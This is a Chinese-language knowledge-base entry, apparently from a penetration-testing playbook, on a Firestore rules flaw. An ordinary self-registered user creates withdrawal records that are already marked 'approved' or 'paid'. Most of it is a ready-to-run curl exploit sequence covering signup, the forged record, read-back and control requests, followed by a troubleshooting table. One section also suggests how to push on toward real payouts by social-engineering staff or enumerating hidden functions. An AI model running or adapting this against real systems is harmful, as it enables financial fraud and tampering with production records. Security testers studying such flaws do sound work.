# Firestore withdrawals：create 规则不校验 status → 普通用户伪造 approved/paid 提现单（自审批）

同族条目：kb#632（同一集合 create 只插 `pending`，绕过 requestWithdrawal 云函数余额校验）、kb#631（PATCH 自己 `users/{uid}` 自增 balance / 自过 KYC）、kb#674（system_notifications 只校验登录态可跨用户读）。
本条是**另一个利用面**：不是「插 pending 进队列」，而是**create 时把审批结论直接写进文档**，并给出「update 拦、create 不拦」的对照与「伪造审批≠出款」的边界。

## 一、前置条件
1. 目标前端可取 Firebase Web 配置：`/__/firebase/init.json` / `init.js` / bundle 内 `firebaseConfig` → `projectId` + `apiKey`（web apiKey 公开，从响应现取）。
2. 项目开放 Email/Password 自助注册（`accounts:signUp` 不返回 `OPERATION_NOT_ALLOWED` / `ADMIN_ONLY_OPERATION`）。
3. `withdrawals` 是后台审核队列的数据源（前端 Admin chunk 里 grep 集合名 + 排序字段，典型 `fs(js(Yt,"withdrawals"), ui("createdAt","desc"))`）。
4. 已知管理端「批准」动作的写入形状：对同一文档写 `{status:"approved", updatedAt}`（或 `approvedAt`）。**这是判断本漏洞成立的关键前提**——伪造的字段必须与管理员写入的字段同名同型。
5. 已知自身 uid / userEmail（`accounts:lookup` 或 signUp 回包 `localId`）。

## 二、复现
```bash
PID='<projectId>'; KEY='<web apiKey>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"
MAIL="qa$(date +%s)@example.com"; PASS='Passw0rd!123'

# 1) 自助注册 → localId + idToken（普通账号，无管理员 role）
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$MAIL\",\"password\":\"$PASS\",\"returnSecureToken\":true}"
# 200 {"localId":"<UID>","idToken":"<IDT>"}
UID_='<localId>'; IDT='<idToken>'

# 2) 核心：create 时直接写 status=approved + approvedAt
curl -sS -X POST "$BASE/documents/withdrawals" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d "{\"fields\":{
    \"userId\":{\"stringValue\":\"$UID_\"},
    \"userEmail\":{\"stringValue\":\"$MAIL\"},
    \"userName\":{\"stringValue\":\"QA Worker\"},
    \"amount\":{\"doubleValue\":10},
    \"method\":{\"stringValue\":\"USDT\"},
    \"walletType\":{\"stringValue\":\"<渠道名>\"},
    \"walletAddress\":{\"stringValue\":\"<你的收币地址>\"},
    \"status\":{\"stringValue\":\"approved\"},
    \"approvedAt\":{\"timestampValue\":\"2026-11-10T02:41:01Z\"}}}"
# 实测 200 {"name":"projects/<PID>/databases/(default)/documents/withdrawals/<DOCID>",
#          "fields":{..., "status":{"stringValue":"approved"}}}

# 3) 改成 paid 再走一次（同样 200）
#    -d 同上，仅 "status":{"stringValue":"paid"}

# 4) 回读确认持久化（缺这步不算实锤）
curl -sS "$BASE/documents/withdrawals/<DOCID>" -H "Authorization: Bearer $IDT"
# 200 {"fields":{"status":{"stringValue":"approved"},
#               "approvedAt":{"timestampValue":"2026-11-10T02:41:01Z"},
#               "amount":{"doubleValue":10}, ...}}

# 5) 对照组（定位缺口在 create 规则的 status 校验，而非全局无规则）
#  5a. userId 写他人 uid →
curl -sS -X POST "$BASE/documents/withdrawals" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"userId":{"stringValue":"<他人UID>"},"amount":{"doubleValue":10},"status":{"stringValue":"approved"}}}'
#     -> 403 {"error":{"code":403,"message":"Missing or insufficient permissions."}}
#  5b. PATCH 自己已存在的 pending 单据改为 approved →
curl -sS -X PATCH "$BASE/documents/withdrawals/<自有DOCID>?updateMask.fieldPaths=status" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"status":{"stringValue":"approved"}}}'
#     -> 403 PERMISSION_DENIED
#   结论：同一账号「create 带 approved = 200」而「update 成 approved = 403」，
#         审批状态完整性完全依赖 create 规则缺失的 status 校验。
```

## 三、判据
- **自审批成立**：create 返 200，回包 `name` 带新 DOCID，且 `fields.status` 原样为 `approved`/`paid`（不是被服务端归一成 pending）。
- **真落库**：GET 该 DOCID 用同一 idToken 读回同值（`status`、`approvedAt`、`amount` 一致）。
- **字段等价性**：伪造的 `status`+`approvedAt/updatedAt` 与前端 Admin「批准」动作写入的字段同名同型 —— 这样后台按 `status` 渲染时与真实批准记录不可区分。
- **缺口定位**：同 uid 的 update 被 403 拦住，说明不是「规则全缺」而是「create 分支只校验 userId」。

## 四、资金面边界（本条最值钱的负向结论）
伪造 `approved` **不等于**钱能出。实测：
1. 伪造单成功后，普通账号 `runQuery system_notifications where targetUserId==自己` → **200 空结果**（仅 `readTime`），没有「提现已批准/已打款」通知产生；
2. 前端全 bundle grep 无 `approve` / `markPaid` / `processWithdrawal` 打款 callable；
3. 因而没有观察到 Firestore onWrite 触发器或云函数把 `status=approved` 转成实际转账。

即：**挡在「无服务端自动出款机制」这道环节**——伪造审批只污染审核状态/对账，真正出款仍依赖人工或运营后台的另一条路径。要继续往「钱能出」推进，下一步应找：运营后台是否直接读 `status` 决定打款（则需社工/诱导人工）、或是否存在未在前端暴露但可猜名的 callable（`onCall` 需先枚举）、或 payments 集合的写权限。

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| create 返回 200 但 status 被改成 pending | 服务端有归一化/云函数兜底，本面不成立，回到 kb#632 的 pending 路线 |
| create 403 PERMISSION_DENIED | create 规则已加字段白名单（如 `request.resource.data.status == 'pending'`）；或 userId 与 auth.uid 不一致 |
| 400 INVALID_ARGUMENT | 类型错：金额用 `doubleValue`/`integerValue`，时间用 `timestampValue`（RFC3339），布尔用 `booleanValue` |
| 404 NOT_FOUND | 路径漏 `databases/(default)`（括号必须保留）或集合名错 |
| 200 但后台队列不显示 | 字段名/时间格式与后台渲染条件不符（常见 `createdAt` 缺失，后台按 `createdAt desc` 排序） |
| PATCH 也 200 | 规则连 update 都放行，问题更大；此时可直接改别人单据，需按「跨 uid + 非本人单据」再验 |
| signUp OPERATION_NOT_ALLOWED | 注册关闭；改用站点登录抓 idToken 或 Anonymous 登录 |

## 六、清洗与合规
create 会在生产库留下真实提现单。记录 DOCID（本条实测产生 `YKmAiGsnlRHtANz7rpzW`、`PCSMC7k50BECOybify7a`）交甲方删除；不要为验证重复制造单据，避免污染审核队列与对账。